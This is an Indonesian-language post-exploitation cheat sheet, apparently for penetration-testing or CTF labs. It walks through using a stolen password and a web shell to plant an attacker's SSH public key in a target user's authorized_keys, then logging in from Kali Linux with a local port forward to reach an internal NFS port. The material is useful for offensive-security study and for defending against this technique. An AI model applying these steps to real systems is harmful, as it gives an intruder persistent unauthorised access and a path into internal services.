# 📌 Linux SSH Key Injection Cheat Sheet

Catatan taktik *Post-Exploitation* untuk menstabilkan shell dan melakukan *Port Forwarding* ketika server target menonaktifkan login SSH menggunakan password (`Permission denied publickey`).

---

## ❓ Kapan Taktik Ini Digunakan?
1. **Web Shell Tidak Stabil:** Ketika kamu hanya punya akses lewat *Reverse Shell* / *Web Shell* yang rentan putus.
2. **Kredensial Valid tapi Ditolak:** Kamu punya password user target (misal: dari hasil dekripsi GPG/database), tapi SSH server hanya menerima autentikasi berbasis kunci (*Key-based Auth*).
3. **Butuh Port Forwarding / Tunneling:** Ketika kamu butuh melakukan *tunneling* port internal (seperti port NFS 2049) ke mesin penyerang (Kali Linux).

---

## 🔑 Konsep Dasar: Gembok & Anak Kunci
* **Kunci Publik (`.pub`):** Diibaratkan sebagai **Gembok**. Ini yang aman untuk ditanam/disuntikkan ke dalam server target.
* **Kunci Privat (Tanpa ekstensi):** Diibaratkan sebagai **Anak Kunci**. Ini rahasia dan wajib tetap berada di mesin Kali Linux kamu.
* **`authorized_keys`:** Sebuah file teks di server target yang berfungsi sebagai "papan gantungan" untuk menampung semua gembok (Kunci Publik) yang diizinkan masuk.

---

## 🛠️ Step-by-Step Eksekusi

### Langkah 1: Buat Sepasang Kunci di Kali Linux
Buka terminal di mesin Kali Linux kamu, lalu buat *key pair* baru:
```bash
ssh-keygen -f id_rsa_target -N ""
```
*Perintah ini menghasilkan dua file: `id_rsa_target` (Privat) dan `id_rsa_target.pub` (Publik).*

Tampilkan dan **copy** seluruh isi dari kunci publik (gembok) tersebut:
```bash
cat id_rsa_target.pub
```

### Langkah 2: Tanam Kunci Publik di Server Target (Lewat Web Shell)
Masuk ke akun user target di web shell menggunakan password yang sudah kamu ketahui:
```bash
su nama_user
# Masukkan password user tersebut
```

Setelah berpindah user, jalankan rangkaian perintah ini untuk membuat folder SSH dan menanamkan kunci publik:
```bash
# 1. Buat folder .ssh tersembunyi
mkdir -p ~/.ssh

# 2. Tanam kunci publik kamu ke dalam file authorized_keys
# (Ganti teks di bawah dengan hasil copy dari Langkah 1)
echo "PASTE_KUNCI_PUBLIK_DI_SINI" >> ~/.ssh/authorized_keys

# 3. Atur hak akses (WAJIB! Jika tidak, SSH akan menolak karena dianggap tidak aman)
chmod 700 ~/.ssh
chmod 600 ~/.ssh/authorized_keys
```

### Langkah 3: Eksekusi Login & Port Forwarding dari Kali Linux
Kembali ke terminal Kali Linux kamu, amankan hak akses kunci privat, lalu lakukan koneksi SSH beserta *Local Port Forwarding* (contoh di bawah meneruskan port NFS 2049):
```bash
# Amankan kunci privat di Kali Linux
chmod 600 id_rsa_target

# Login SSH + Port Forwarding
ssh -i id_rsa_target nama_user@IP_TARGET -L 2049:localhost:2049
```
* **`-i id_rsa_target`**: Menggunakan anak kunci yang sudah kamu buat.
* **`-L 2049:localhost:2049`**: Membuka jalur port 2049 server target agar bisa diakses langsung lewat `localhost:2049` di mesin Kali Linux kamu.

---

## ⚠️ Troubleshooting
Jika kamu tetap mendapati eror `Permission denied (publickey)` setelah penanaman:
1. **Pastikan Satu Baris:** Kunci publik di dalam file `authorized_keys` harus berupa satu baris panjang utuh. Jangan sampai ada *line break* (ganti baris) yang tidak sengaja terbuat akibat perintah `echo`.
2. **Periksa Hak Milik (Ownership):** Pastikan folder `.ssh` dan file `authorized_keys` benar-benar dimiliki oleh user tersebut, bukan oleh user `root` atau `apache`.
